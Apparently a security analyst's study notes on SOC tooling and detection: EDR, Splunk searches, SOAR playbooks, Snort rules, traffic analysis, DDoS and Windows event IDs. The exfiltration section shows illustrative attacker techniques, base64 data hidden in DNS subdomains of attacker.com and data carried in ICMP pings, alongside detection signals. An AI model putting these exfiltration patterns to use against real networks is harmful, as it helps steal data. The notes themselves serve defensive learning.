| **Response capability** | Quarantine files only | Isolate host, kill processes, rollback changes |
| **Obfuscated attacks** | Often misses them | Detects via behavioral analysis |
| **PowerShell attacks** | Largely blind | Captures all command line activity |
| **Forensic data** | Minimal | Full timeline of all endpoint activity |
| **Real-time monitoring** | No | Yes — continuous |

---

### What EDR Can Detect That AV Misses
✅ Obfuscated PowerShell script execution
✅ Living off the land attacks (LOLBins) — using legitimate tools
✅ Process injection into legitimate processes
✅ Suspicious parent-child process relationships
✅ C2 beaconing and unusual outbound connections
✅ Fileless malware running only in memory
✅ Registry-based persistence mechanisms
✅ Lateral movement using stolen credentials
✅ Data exfiltration to external IP addresses
---

### Common EDR Solutions
| Tool | Vendor |
|------|--------|
| **CrowdStrike Falcon** | CrowdStrike |
| **SentinelOne** | SentinelOne |
| **Microsoft Defender for Endpoint** | Microsoft |
| **Carbon Black** | VMware |
| **Cortex XDR** | Palo Alto Networks |
| **Elastic EDR** | Elastic |

---

### EDR Alert Investigation Workflow
EDR alert triggered
↓
Review telemetry — process tree, network connections, command line
↓
Identify parent-child process relationship
↓
Check command line arguments for suspicious activity
↓
Review network connections — external IPs, unusual ports
↓
Check file and registry modifications
↓
Search threat intelligence for IOCs
↓
False Positive → Document and close
True Positive → Isolate endpoint, escalate to L2
---

### Key Suspicious Indicators in EDR Telemetry
| Indicator | Why Suspicious |
|-----------|---------------|
| `cmd.exe` or `powershell.exe` spawned by `word.exe` | Office macro executing shell |
| Encoded PowerShell commands (`-EncodedCommand`) | Obfuscation technique |
| `svchost.exe` with unusual parent process | Process injection |
| Outbound connection to non-standard port | C2 communication |
| Mass file renaming with new extensions | Ransomware encryption |
| New registry run key created | Persistence mechanism |
| `whoami`, `net user`, `ipconfig` executed in sequence | Discovery phase |
| Large outbound data transfer at unusual hours | Data exfiltration |
## Splunk — SIEM Fundamentals

### What is Splunk?
Splunk is one of the leading SIEM solutions in the market. It
allows security teams to collect, analyze and correlate network
and machine logs in real time for threat detection, investigation
and incident response.

---

### Splunk Architecture — Three Core Components
| Component | Role | Description |
|-----------|------|-------------|
| **Splunk Forwarder** | Data collection | Lightweight agent installed on endpoints that collects and sends data to Splunk |
| **Splunk Indexer** | Data processing | Receives data from forwarders, parses and normalizes it into field-value pairs, stores as searchable events |
| **Splunk Search Head** | Data analysis | Where analysts search, analyze and visualize indexed log data using SPL |

### Data Flow
Endpoint/Log Source
↓
Splunk Forwarder (collect and send)
↓
Splunk Indexer (parse, normalize, store as events)
↓
Splunk Search Head (search, analyze, visualize)
↓
SOC Analyst (investigate and respond)
---

### SPL — Search Processing Language

#### Basic SPL Syntax
index=* sourcetype=* keyword | command | command
#### Most Useful SPL Commands
| Command | Purpose | Example |
|---------|---------|---------|
| `search` | Filter events by keyword | `search failed login` |
| `index=` | Specify which index to search | `index=windows` |
| `sourcetype=` | Filter by log source type | `sourcetype=WinEventLog` |
| `\|table` | Display specific fields as a table | `\| table _time, src_ip, user` |
| `\|stats` | Calculate statistics | `\| stats count by src_ip` |
| `\|sort` | Sort results | `\| sort -count` |
| `\|head` | Show first N results | `\| head 10` |
| `\|tail` | Show last N results | `\| tail 10` |
| `\|dedup` | Remove duplicate results | `\| dedup src_ip` |
| `\|rename` | Rename a field | `\| rename src_ip as Source` |
| `\|eval` | Create calculated fields | `\| eval status=if(code=200,"OK","Error")` |
| `\|where` | Filter results with conditions | `\| where count > 100` |
| `\|rex` | Extract fields using regex | `\| rex field=_raw "user=(?P<user>\w+)"` |
| `\|timechart` | Create time-based charts | `\| timechart count by EventCode` |
| `\|lookup` | Enrich data with external tables | `\| lookup threat_intel ip as src_ip` |

---

### Common SOC Splunk Searches

**Brute force detection:**
```spl
index=windows sourcetype=WinEventLog EventCode=4625
| stats count by src_ip, user
| where count > 10
| sort -count
```
## Splunk — SOC Lab Setup

### Setting Up a Personal SOC Lab with Splunk
Building a home SOC lab with Splunk is one of the best ways to
practice log analysis, detection writing and SIEM searches
outside of a job.

**Basic lab setup workflow:**
1. Install Splunk (free Enterprise trial or Splunk Free)
2. Start Splunk service (splunk start)
3. Enable boot-start so it survives reboots
4. Add log sources — Windows Event Logs, Sysmon, Linux syslog
5. Use splunk add oneshot to quickly test with sample log files
6. Practice SPL searches against your ingested data
7. Build dashboards and alerts to simulate real SOC work

---

### Splunk CLI vs Web Interface
| | CLI | Web Interface |
|---|---|---|
| **Use case** | Server administration, automation, scripting | Searching, dashboards, visualization |
| **Commands** | start, stop, restart, status, add oneshot | SPL search bar, Search & Reporting app |
| **Best for** | Setting up and maintaining the Splunk server | Day-to-day analyst investigation work |

---

### Practicing with splunk add oneshot
The `oneshot` command is extremely useful for lab practice —
it lets you quickly load a single log file for testing without
setting up a full forwarder pipeline.

```bash
# Add a sample auth.log for practice
splunk add oneshot /var/log/auth.log -index main -sourcetype syslog

# Add a Sysmon export for practice
splunk add oneshot sysmon_export.xml -index windows -sourcetype XmlWinEventLog
```

This is ideal for testing SPL searches against real-world sample
data (like TryHackMe pcaps or sample logs) without building a
full ingestion pipeline.

---

### SOC Lab Build Checklist
✅ Install Splunk and verify with splunk status
✅ Enable boot-start for persistence across reboots
✅ Set up at least one Windows VM forwarding Sysmon logs
✅ Set up at least one Linux VM forwarding auth.log via syslog
✅ Use splunk add oneshot to test sample TryHackMe log files
✅ Practice writing SPL searches from your soc-notes.md examples
✅ Build at least one dashboard (failed logins, process creation)
✅ Create at least one alert (ex: 10+ failed logins in 5 minutes)
✅ Document your lab setup as a portfolio project on GitHub

**Failed logins followed by success:**
```spl
index=windows sourcetype=WinEventLog EventCode=4625 OR EventCode=4624
| stats count by user, EventCode
| sort user
```

**PowerShell execution:**
```spl
index=windows sourcetype=WinEventLog EventCode=4104
| table _time, ComputerName, ScriptBlockText
```

**Unusual outbound connections:**
```spl
index=network sourcetype=firewall action=allowed
| stats count by dest_ip, dest_port
| where count < 5
| sort count
```

**New user created:**
```spl
index=windows sourcetype=WinEventLog EventCode=4720
| table _time, ComputerName, TargetUserName, SubjectUserName
```

---

### Common Windows Event IDs to Know
| Event ID | Description |
|----------|-------------|
| `4624` | Successful login |
| `4625` | Failed login |
| `4634` | Account logoff |
| `4720` | New user account created |
| `4722` | User account enabled |
| `4725` | User account disabled |
| `4728` | User added to security group |
| `4732` | User added to local group |
| `4768` | Kerberos ticket requested |
| `4769` | Kerberos service ticket requested |
| `4776` | NTLM authentication attempted |
| `4104` | PowerShell script block logged |
| `7045` | New service installed |

---

### Splunk Investigation Workflow for SOC Analysts
1. Receive alert from Splunk
2. Open the alert in Search Head
3. Review the triggering event and raw log data
4. Expand the time window to get context around the event
5. Search for related events on the same host/user/IP
6. Use stats and table commands to identify patterns
7. Check threat intelligence for known IOCs
8. Determine: False Positive or True Positive?
9. Document findings in the ticket
10. Escalate to L2 if True Positive
---

### Splunk vs Other SIEM Solutions
| | Splunk | Microsoft Sentinel | QRadar | Elastic SIEM |
|---|---|---|---|---|
| **Type** | Commercial | Cloud-native | Commercial | Open source option |
| **Query language** | SPL | KQL | AQL | EQL/Lucene |
| **Ease of use** | High | High | Medium | Medium |
| **Cost** | High | Pay per use | High | Low/Free |
| **Best for** | Enterprise SOC | Azure environments | IBM environments | Cost-conscious teams |
## SOAR (Security Orchestration, Automation and Response)

### What is SOAR?
SOAR is a platform that unifies all security tools used in a SOC
into a single interface, allowing analysts to operate SIEM, EDR,
firewall, threat intelligence and ticketing systems without
switching between tools. It also automates repetitive tasks
through playbooks.

---

### The Problem SOAR Solves — Manual Tool Switching
**Example: VPN Brute Force Investigation (without SOAR)**
Alert triggered in SIEM
↓
Switch to SIEM → Check if user normally uses that IP
↓
Switch to Threat Intelligence → Check IP reputation
↓
Switch to IAM Tool → Disable user if successful login found
↓
Switch to Ticketing System → Open and track the incident
Each switch wastes time, introduces human error and slows
response. With SOAR, all of this happens in one interface
— or automatically via a playbook.

---

### SOAR Core Capabilities
| Capability | Description |
|------------|-------------|
| **Orchestration** | Connects and integrates all security tools into one unified interface |
| **Automation** | Automates repetitive manual tasks through playbooks |
| **Response** | Executes response actions (block IP, disable user, isolate host) automatically or with one click |
| **Case Management** | Tracks incidents and analyst actions in one place |
| **Reporting** | Generates reports on incident metrics and analyst performance |

---

### SOAR vs SIEM
| | SIEM | SOAR |
|---|---|---|
| **Primary function** | Collect, correlate and alert on logs | Automate and orchestrate the response |
| **Human interaction** | High — analysts manually investigate | Lower — automates repetitive tasks |
| **Tool integration** | Collects logs from tools | Controls and operates tools |
| **Response capability** | None — detection only | Yes — automated response actions |
| **Works with** | Log sources | SIEM, EDR, TI, IAM, firewall, ticketing |

---

### SOAR Playbooks
A playbook is a predefined automated workflow triggered by a
specific alert type. It replaces the manual multi-tool process
with automated actions.

**Example Playbook — VPN Brute Force:**
Trigger: SIEM alert — 10+ failed VPN logins from same IP

Automated Steps:

1. Query SIEM → Check if IP is known for this user
2. Query Threat Intelligence → Check IP reputation score
3. If IP is malicious → Auto-block IP in firewall
4. If successful login detected → Auto-disable user in IAM
5. Create ticket in ticketing system with all findings
6. Notify L2 analyst via email or Slack
7. Request analyst approval for further response actions
**Example Playbook — Phishing Email:**
Trigger: User reports phishing email

Automated Steps:

1. Extract sender, links and attachments from email
2. Query Threat Intelligence for sender domain and links
3. Scan attachments with antivirus
4. If malicious → Delete email from all mailboxes
5. Block sender domain in email gateway
6. Check if any user clicked the link (SIEM query)
7. If clicked → Isolate endpoint via EDR
8. Create incident ticket with full timeline
9. Notify affected users
---

### Tools SOAR Integrates With
| Category | Examples |
|----------|---------|
| **SIEM** | Splunk, Microsoft Sentinel, QRadar |
| **EDR** | CrowdStrike, SentinelOne, Defender |
| **Threat Intelligence** | VirusTotal, MISP, Shodan |
| **Firewall** | Palo Alto, Fortinet, Cisco |
| **IAM** | Active Directory, Okta, Azure AD |
| **Ticketing** | ServiceNow, Jira |
| **Email** | Microsoft 365, Google Workspace |
| **Communication** | Slack, Microsoft Teams |

---

### Popular SOAR Platforms
| Platform | Vendor |
|----------|--------|
| **Splunk SOAR** | Splunk |
| **Palo Alto XSOAR** | Palo Alto Networks |
| **Microsoft Sentinel** | Microsoft (built-in SOAR) |
| **IBM QRadar SOAR** | IBM |
| **Shuffle** | Open source |

---

### Benefits of SOAR for SOC Analysts
✅ No more switching between 5+ tools during investigation
✅ Repetitive tasks automated — analysts focus on complex work
✅ Faster response time (MTTR significantly reduced)
✅ Consistent process — playbooks ensure no steps are missed
✅ Full audit trail of all automated and manual actions
✅ Reduces analyst burnout from alert fatigue
✅ Scales with alert volume without adding headcount
---

### SOAR Investigation Workflow
Alert triggered in SIEM
↓
SOAR automatically enriches alert with context
(threat intel, user info, IP reputation)
↓
Playbook executes automated response steps
↓
Analyst reviews enriched alert in SOAR interface
↓
Analyst approves or modifies automated actions
↓
Final response — contain, eradicate, recover
↓
Case closed and documented in ticketing system
## Network Traffic Analysis (NTA)

### What is NTA?
Network Traffic Analysis is the process of capturing, inspecting
and analyzing data as it flows through a network to gain complete
visibility and understand what is being communicated inside and
outside the network.

---

### Why NTA Matters
| Use Case | Description |
|----------|-------------|
| **Monitor network performance** | Identify slow networks, bandwidth issues and unusual spikes |
| **Detect abnormalities** | Sudden performance peaks, unusual protocols, unexpected connections |
| **Inspect suspicious communication** | DNS exfiltration, malicious file downloads, lateral movement |

### From a SOC Perspective NTA Helps With
| SOC Activity | How NTA Helps |
|-------------|---------------|
| **Threat Detection** | Identify C2 traffic, beaconing, data exfiltration |
| **Incident Response** | Reconstruct attacks by replaying captured traffic |
| **Alert Validation** | Verify and validate SIEM alerts with raw packet evidence |

---

### Network Types
| Type | Description | Example |
|------|-------------|---------|
| **LAN** (Local Area Network) | Connects devices within a limited area | Home, office, school building |
| **WAN** (Wide Area Network) | Connects multiple networks across large geographic areas | The Internet |

---

### Network Traffic Sources
| Source Type | Description | Examples |
|-------------|-------------|---------|
| **Endpoint Devices** | Traffic generated by end-user machines | Laptops, workstations, servers, phones |
| **Intermediary Devices** | Traffic passing through routing/forwarding devices | Routers, switches, firewalls, proxies |

Both source types can be found within LAN and WAN environments.

---

### Common Malicious Traffic Patterns to Detect
| Pattern | Description | Protocol |
|---------|-------------|---------|
| **DNS Exfiltration** | Data hidden in DNS queries and responses | DNS (port 53) |
| **C2 Beaconing** | Regular outbound connections at fixed intervals | HTTP/S, DNS |
| **Lateral Movement** | SMB or RDP connections between internal hosts | SMB, RDP |
| **Malicious Downloads** | Suspicious file downloads over HTTP | HTTP (port 80) |
| **Port Scanning** | Many connection attempts across multiple ports | TCP/UDP |
| **Fragmentation Attack** | IP packets broken into tiny pieces to evade IDS | IP layer |
| **Large Data Transfers** | Unusually large outbound transfers | Any protocol |

---

### NTA Tools
| Tool | Type | Purpose |
|------|------|---------|
| **Wireshark** | GUI | Full packet capture and analysis |
| **tcpdump** | CLI | Command-line packet capture |
| **tshark** | CLI | Command-line version of Wireshark |
| **Zeek** | Framework | Network monitoring and log generation |
| **Suricata** | IDS/IPS | Real-time traffic analysis and alerting |
| **Snort** | IDS | Signature-based traffic detection |
| **NetworkMiner** | GUI | Passive network forensics and file extraction |

---

### Fragmentation Attack — How IDS Evasion Works
Normal packet: [HEADER][MALICIOUS PAYLOAD]
↓ Fragmented
Fragment 1: [HEADER][MALI]
Fragment 2: [HEADER][CIOUS]
Fragment 3: [HEADER][ PAYLOAD]

IDS inspects each fragment individually:

. Fragment 1: MALI → not matching any signature
. Fragment 2: CIOUS → not matching any signature
. Fragment 3: PAYLOAD → not matching any signature

Reassembled at destination:

. Full payload: MALICIOUS PAYLOAD → now executes

**Defense:** Configure IDS to reassemble fragments before
inspection, or alert on excessive fragmentation.

---

### NTA SOC Checklist
✅ Monitor for DNS queries to unknown or newly registered domains
✅ Alert on large outbound data transfers
✅ Check for beaconing patterns (regular intervals to same IP)
✅ Monitor SMB and RDP between internal hosts
✅ Flag connections to known malicious IPs (threat intel)
✅ Alert on unusual ports or protocols
✅ Check for fragmented packets (possible IDS evasion)
✅ Review HTTP traffic for suspicious user agents or URIs
✅ Monitor for cleartext credential transmission
## Data Exfiltration Detection

### What is Data Exfiltration?
Data exfiltration is the unauthorized transfer of sensitive data
from a computer or network to an external destination. It is
typically the final goal of an attacker after compromising a
system, and maps to the **Actions on Objectives** phase of the
Cyber Kill Chain.

---

### Common Data Exfiltration Methods
| Method | Protocol | Why Attackers Use It |
|--------|----------|---------------------|
| **DNS Exfiltration** | DNS (port 53) | Commonly allowed through firewalls, less inspected |
| **HTTP Exfiltration** | HTTP (port 80) | Blends with normal web traffic, traverses firewalls |
| **HTTPS Exfiltration** | HTTPS (port 443) | Encrypted — harder to inspect content |
| **FTP Exfiltration** | FTP (port 21) | Can move large files, often misconfigured |
| **ICMP Tunneling** | ICMP | Ping traffic commonly allowed, less strictly inspected |
| **Email Exfiltration** | SMTP (port 25) | Blends with normal email traffic |
| **Cloud Storage** | HTTPS | Uploads to Dropbox, Google Drive, OneDrive |

---

### DNS Exfiltration — How it Works
Normal DNS query: what is the IP of google.com?
Exfiltration DNS: what is the IP of
U2Vuc2l0aXZlRGF0YQ==.attacker.com?
(Base64 encoded stolen data as subdomain)

The DNS resolver forwards the query to attacker.com
The attacker's DNS server decodes the stolen data
No firewall blocks it — it looks like a DNS query!

**Detection signals:**
🚩 High volume of DNS queries to a single domain
🚩 Unusually long subdomain names (encoded data)
🚩 DNS queries with non-existent domain responses (NXDOMAIN)
🚩 DNS queries at regular intervals (automated beaconing)
🚩 Unknown or newly registered domains in DNS logs
🚩 Large DNS response sizes

---

### HTTP Exfiltration — How it Works
Normal HTTP: GET /index.html HTTP/1.1

Exfiltration via:

POST body → stolen data in request body
URL parameters → data=U2Vuc2l0aXZlRGF0YQ==
HTTP headers → custom headers with encoded data
Cookie values → session=U2Vuc2l0aXZlRGF0YQ==
Chunked encoding → data split across many requests

**Detection signals:**
🚩 Large POST requests to external IP addresses
🚩 Unusual or unknown User-Agent strings
🚩 HTTP to IP addresses instead of domain names
🚩 Encoded data in URLs or headers (Base64, hex)
🚩 High volume of requests to same external host
🚩 Outbound HTTP to non-standard ports

---

### FTP Exfiltration — How it Works
Attacker compromises FTP credentials or misconfigured server
↓
Connects to internal FTP server
↓
Downloads sensitive files in bulk
↓
Transfers to external FTP server under attacker control

**Detection signals:**
🚩 FTP connections to external IP addresses
🚩 Large file transfers over FTP
🚩 FTP login attempts from unusual source IPs
🚩 Connections outside business hours
🚩 Compromised or ephemeral FTP accounts
🚩 FTP traffic on non-standard ports

---

### ICMP Exfiltration — How it Works
Normal ping: ICMP Echo Request → small payload (usually empty)

Exfiltration: ICMP Echo Request → payload contains stolen data
e.g., ping attacker.com with data in ICMP payload

Attacker captures ICMP packets and extracts the hidden data

**Detection signals:**
🚩 ICMP packets with unusually large payloads
🚩 High volume of ICMP traffic to external IPs
🚩 ICMP traffic at regular intervals
🚩 ICMP payload containing readable strings or Base64
🚩 ICMP to destinations never pinged before

---

### Universal Exfiltration Detection Checklist
✅ Monitor for large outbound data transfers at unusual hours
✅ Alert on connections to newly registered or unknown domains
✅ Inspect DNS query length and frequency
✅ Monitor ICMP payload sizes
✅ Alert on FTP connections to external IPs
✅ Inspect HTTP POST body sizes
✅ Use DLP (Data Loss Prevention) tools
✅ Baseline normal traffic and alert on deviations
✅ Check for encoding patterns (Base64, hex) in traffic
✅ Monitor cloud storage uploads (Dropbox, Google Drive)

---

### Detection Tools for Exfiltration
| Tool | What it Detects |
|------|----------------|
| **Wireshark/tcpdump** | Inspect packet payloads manually |
| **Suricata/Snort** | Signature-based detection rules for known patterns |
| **Zeek** | DNS, HTTP and connection logs with metadata |
| **SIEM** | Correlate large transfer alerts across log sources |
| **DLP Solution** | Detect sensitive data leaving the network |
| **DNS Firewall** | Block known malicious domains and flag suspicious queries |

---

### Splunk Searches for Exfiltration Detection

**High volume DNS queries:**
```spl
index=dns
| stats count by query
| where count > 100
| sort -count
```

**Large outbound HTTP POST:**
```spl
index=network sourcetype=proxy method=POST
| where bytes_out > 1000000
| table _time, src_ip, dest_ip, url, bytes_out
```

**ICMP with large payload:**
```spl
index=network protocol=icmp
| where packet_size > 100
| table _time, src_ip, dest_ip, packet_size
```
## Snort — IDS/IPS Fundamentals

### IDS vs IPS — Core Difference
| | IDS (Intrusion Detection System) | IPS (Intrusion Prevention System) |
|---|---|---|
| **Action on threat** | Creates an alert | Terminates the connection |
| **Traffic flow** | Passive — monitors only | Active — sits inline |
| **Response** | Notify analyst | Block automatically |
| **Risk** | None — read only | Can block legitimate traffic |

---

### IDS Types
| Type | Scope | Action on Signature Match |
|------|-------|--------------------------|
| **NIDS** (Network IDS) | Entire subnet | Creates an alert |
| **HIDS** (Host IDS) | Single endpoint | Creates an alert |

---

### IPS Types
| Type | Scope | Detection Method | Action on Match |
|------|-------|-----------------|----------------|
| **NIPS** (Network IPS) | Entire subnet | Signature-based | Terminates connection |
| **NBA** (Network Behaviour Analysis) | Entire subnet | Anomaly-based | Terminates connection |
| **WIPS** (Wireless IPS) | Wireless network | Signature-based | Terminates connection |
| **HIPS** (Host IPS) | Single endpoint | Signature-based | Terminates connection |

---

### Snort Operating Modes
| Mode | Description | Use Case |
|------|-------------|---------|
| **Sniffer Mode** | Reads and displays IP packets in the console | Quick traffic inspection |
| **Packet Logger Mode** | Logs all inbound and outbound IP packets | Traffic recording for analysis |
| **NIDS Mode** | Logs packets deemed malicious by user-defined rules | Detection and alerting |
| **NIPS Mode** | Drops packets deemed malicious by user-defined rules | Active threat blocking |

---

### Snort Rule Structure
action protocol src_ip src_port direction dest_ip dest_port (options)

Example:
alert tcp any any -> 192.168.1.0/24 80 (msg:"HTTP Traffic Detected"; sid:1000001; rev:1;)

| Part | Description | Example |
|------|-------------|---------|
| **action** | What to do when rule matches | alert, drop, log, reject |
| **protocol** | Protocol to match | tcp, udp, icmp, ip |
| **src_ip** | Source IP or network | any, 192.168.1.0/24 |
| **src_port** | Source port | any, 80, 1:1024 |
| **direction** | Traffic direction | -> (one way), <> (both ways) |
| **dest_ip** | Destination IP or network | any, 192.168.1.0/24 |
| **dest_port** | Destination port | any, 80, 443 |
| **msg** | Alert message | "HTTP Traffic Detected" |
| **sid** | Unique rule ID | sid:1000001 |
| **rev** | Rule revision number | rev:1 |

---

### Common Snort Rule Examples
```bash
# Detect ICMP ping
alert icmp any any -> any any (msg:"ICMP Ping Detected"; sid:1000001; rev:1;)

# Detect SSH brute force (multiple connections)
alert tcp any any -> any 22 (msg:"SSH Brute Force Attempt"; \
threshold:type both, track by_src, count 5, seconds 60; sid:1000002; rev:1;)

# Detect FTP login attempt
alert tcp any any -> any 21 (msg:"FTP Login Attempt"; \
content:"USER"; sid:1000003; rev:1;)

# Detect HTTP GET request
alert tcp any any -> any 80 (msg:"HTTP GET Request"; \
content:"GET"; http_method; sid:1000004; rev:1;)

# Drop malicious traffic (NIPS mode)
drop tcp any any -> any any (msg:"Malicious Traffic Blocked"; \
content:"malware"; sid:1000005; rev:1;)
```

---

### Snort Rule Actions
| Action | Description |
|--------|-------------|
| `alert` | Generate an alert and log the packet |
| `log` | Log the packet only, no alert |
| `drop` | Block and log the packet (NIPS mode) |
| `reject` | Block, log and send TCP reset or ICMP unreachable |
| `pass` | Ignore the packet |
## Web Security Essentials

### How a Web Request Works
User types URL in browser
↓
Browser sends HTTP/HTTPS request to web server
↓
Web server processes the request (Apache, Nginx, IIS)
↓
Application retrieves data from database if needed
↓
Server sends HTTP response back to browser
↓
Browser renders the page for the user

---

### Web Security Defense Layers
| Layer | Control | Description |
|-------|---------|-------------|
| **Network** | Firewall | Controls inbound and outbound traffic |
| **Application** | WAF | Filters malicious HTTP requests before they reach the app |
| **Endpoint** | Antivirus / EDR | Protects the host machine from malware |
| **Performance** | CDN | Caches and serves content closer to users, also absorbs DDoS |
| **Code** | Patch Management | Keeps dependencies and web server up to date |
| **Access** | Strong Authentication | MFA, least privilege for admin panels and code repos |

---

### Web Security Best Practices
| Practice | Description | Why it Matters |
|----------|-------------|----------------|
| **Patch Management** | Keep app dependencies, web server and OS updated | Fixes known CVEs before attackers exploit them |
| **Strong Authentication** | MFA for admin panels, code repos and host access | Prevents unauthorized access even with stolen passwords |
| **WAF** | Deploy as an additional protection layer | Blocks SQLi, XSS and other web attacks at the edge |
| **CDN** | Serve cached content from distributed servers | Reduces latency and absorbs DDoS attacks |
| **Antivirus/EDR** | Protect endpoints and servers from malware | Detects malicious files on the host machine |
| **HTTPS** | Encrypt all traffic with TLS | Prevents MITM attacks and credential interception |
| **Input Validation** | Validate and sanitize all user input | Prevents injection attacks |
| **Least Privilege** | Limit database and app permissions | Reduces blast radius of a compromise |
| **Logging and Monitoring** | Log all access and errors | Enables detection and forensic investigation |
| **Backups** | Regular tested backups | Enables recovery from ransomware and data loss |

---

### Common Web Server Software
| Software | Common Use |
|----------|-----------|
| **Apache** | Most widely used, commonly hosts WordPress |
| **Nginx** | High performance, reverse proxy and load balancer |
| **IIS** | Microsoft web server for Windows environments |
| **LiteSpeed** | High performance, popular with shared hosting |
| **Tomcat** | Java application server |

---

### WAF vs Firewall vs IDS
| | Firewall | WAF | IDS |
|---|---|---|---|
| **Operates at** | Network layer | Application layer (HTTP) | Network or host layer |
| **Inspects** | IP, ports, protocols | HTTP requests and responses | Traffic patterns and signatures |
| **Blocks** | Unauthorized connections | Malicious web requests | Alerts only (IDS), blocks (IPS) |
| **Best against** | Network attacks | SQLi, XSS, CSRF, web attacks | Known attack signatures |

---

### Web Security Checklist for SOC Analysts
✅ Verify WAF is active and rules are up to date
✅ Monitor web server logs for suspicious requests
✅ Check for failed authentication attempts on admin panels
✅ Alert on SQL injection patterns in HTTP logs
✅ Monitor for unusual file uploads or downloads
✅ Check patch status of web server and dependencies
✅ Verify HTTPS is enforced (no HTTP fallback)
✅ Monitor CDN for DDoS absorption metrics
✅ Check antivirus status on host machines
✅ Review access logs for unusual geographic locations
## Detecting Web DDoS Attacks

### DoS vs DDoS
| | DoS | DDoS |
|---|---|---|
| **Source** | Single machine | Thousands/millions of machines (botnet) |
| **Scale** | Small | Massive |
| **Difficulty to block** | Easy — block one IP | Hard — millions of IPs |
| **Coordination** | None | Coordinated botnet |
| **Impact** | Limited | Can take down large services |

---

### Why DDoS Attacks Matter
When a DDoS attack succeeds:
- Customers cannot log in, shop or access services
- Businesses lose revenue for every minute of downtime
- Brand reputation and customer trust are damaged
- Can be used as a distraction while another attack occurs

---

### Types of Web DDoS Attacks
| Attack Type | How it Works | Target |
|-------------|-------------|--------|
| **Slowloris** | Sends many partial HTTP requests to keep connections open and tie up server resources | Web server connection pool |
| **HTTP Flood** | Sends massive volume of HTTP GET or POST requests to overwhelm the server | Web server CPU and bandwidth |
| **Cache Bypass** | Bypasses CDN edge servers using unique URLs, forcing the origin server to respond to every request | Origin server directly |
| **Oversized Query** | Sends large, resource-intensive requests forcing the server to do expensive processing | Server CPU and memory |
| **Login/Form Abuse** | Floods authentication endpoints with login attempts or password resets | Auth logic and database |
| **Faulty Input Validation Abuse** | Exploits poorly designed input handling to crash or overload the server | Application logic |

---

### DDoS Attack Layers
| Layer | OSI Layer | Example Attacks |
|-------|-----------|----------------|
| **Volumetric** | Layer 3/4 | UDP flood, ICMP flood, DNS amplification |
| **Protocol** | Layer 3/4 | SYN flood, Ping of Death, Smurf attack |
| **Application** | Layer 7 | HTTP flood, Slowloris, cache bypass |

---

### DDoS Mitigation Controls
| Control | Description | Protects Against |
|---------|-------------|-----------------|
| **CDN** | Caches content at edge servers closest to users, absorbs traffic volume | Volumetric and application attacks |
| **Load Balancer** | Distributes traffic across multiple servers, reroutes if one fails | Server overload |
| **WAF** | Filters malicious HTTP requests at the application layer | HTTP flood, Slowloris, login abuse |
| **CAPTCHA** | Differentiates humans from bots on login and form pages | Login/form abuse, automated floods |
| **Rate Limiting** | Limits requests per IP per time window | HTTP floods, login abuse |
| **IP Reputation Blocking** | Blocks known botnet IP ranges | All DDoS types |
| **Anycast Routing** | Distributes attack traffic across multiple data centers | Volumetric attacks |
| **SIEM** | Correlates logs to detect anomalous traffic patterns | Detection and alerting |

---

### How CDN Helps Against DDoS
Without CDN:
All traffic → Origin server → Server overwhelmed → Downtime

With CDN:
Most traffic → CDN edge servers (cached content served)
Only uncached → Origin server (small fraction of total)
DDoS traffic → Absorbed and filtered at CDN edge

CDN also provides **load balancing** — distributing traffic
across multiple servers so no single server is overloaded,
and rerouting requests if one becomes unavailable.

---

### DDoS Detection Signals in SIEM
| Signal | What it Indicates |
|--------|------------------|
| Sudden spike in request rate from many IPs | Volumetric DDoS |
| Many requests with identical patterns | HTTP flood botnet |
| Connections staying open but sending no data | Slowloris attack |
| High rate of requests to `/login` or `/reset` | Login/form abuse |
| Requests bypassing CDN cache (unique URLs) | Cache bypass attack |
| Same request hitting origin server repeatedly | Cache bypass |
| Requests with oversized query strings or bodies | Oversized query attack |

---

### Splunk Search for DDoS Detection
```spl
# Detect HTTP flood — high request rate per source IP
index=web sourcetype=access_combined
| stats count by src_ip
| where count > 1000
| sort -count

# Detect login abuse
index=web sourcetype=access_combined uri="/login" method=POST
| stats count by src_ip
| where count > 50
| sort -count

# Detect slowloris — many open connections from same IP
index=network
| stats count by src_ip, connection_state
| where connection_state="SYN_SENT" AND count > 100
```

---

### DDoS Response Checklist for SOC Analysts
✅ Confirm attack by checking traffic volume spike in SIEM
✅ Identify attack type (volumetric, protocol, application)
✅ Check CDN logs for traffic absorption metrics
✅ Enable rate limiting on affected endpoints immediately
✅ Block top attacking IP ranges at firewall/WAF
✅ Enable CAPTCHA on login and form pages if not already active
✅ Notify the business of potential service degradation
✅ Contact CDN provider to activate DDoS protection mode
✅ Document attack timeline, volume and source IPs
✅ Review and update WAF rules after attack
## Windows Logging for SOC

### Windows Event Viewer
Event Viewer is Microsoft Windows's built-in tool that acts as a
centralized repository for three main log categories:

| Log Category | Description | Examples |
|-------------|-------------|---------|
| **System** | OS and hardware events | Driver failures, system startup/shutdown |
| **Security** | Authentication and access events | Logons, privilege use, account changes |
| **Application** | App-specific events | Software errors, application crashes |

---

### The Two Most Important Security Event IDs
| Event ID | Event | Why it Matters |
|----------|-------|----------------|
| **4624** | Successful Logon | Detect suspicious RDP/network logins and identify the starting point of an attack |
| **4625** | Failed Logon | Detect brute force, password spraying or vulnerability scanning |

---

### Complete Windows Security Event ID Reference

#### Authentication Events
| Event ID | Description | SOC Use Case |
|----------|-------------|-------------|
| **4624** | Successful logon | Detect suspicious RDP, network or off-hours logins |
| **4625** | Failed logon | Detect brute force and password spraying |
| **4634** | Account logoff | Track session duration |
| **4648** | Logon using explicit credentials | Detect pass-the-hash or credential reuse |
| **4768** | Kerberos TGT requested | Detect Kerberos attacks |
| **4769** | Kerberos service ticket requested | Detect lateral movement |
| **4771** | Kerberos pre-auth failed | Detect AS-REP roasting |
| **4776** | NTLM authentication attempted | Detect NTLM relay attacks |

#### Account Management Events
| Event ID | Description | SOC Use Case |
|----------|-------------|-------------|
| **4720** | User account created | Detect unauthorized account creation |
| **4722** | User account enabled | Detect re-enabling of disabled accounts |
| **4723** | User changed their password | Track password changes |
| **4724** | User's password was reset | Detect unauthorized password resets |
| **4725** | User account disabled | Track account disabling |
| **4726** | User account deleted | Detect account deletion |
| **4738** | User account changed | Detect account modification |
| **4732** | User added to security group | Detect privilege escalation |
| **4733** | User removed from security group | Track group membership changes |
| **4728** | User added to global group | Detect unauthorized group changes |

#### Process and System Events
| Event ID | Log | Description | SOC Use Case |
|----------|-----|-------------|-------------|
| **4688** | Security | Process creation | Detect malicious process execution |
| **7045** | System | New service installed | Detect malware persistence |
| **1102** | Security | Audit log cleared | Detect attacker covering tracks |
| **4698** | Security | Scheduled task created | Detect persistence mechanisms |
| **4702** | Security | Scheduled task modified | Detect task tampering |

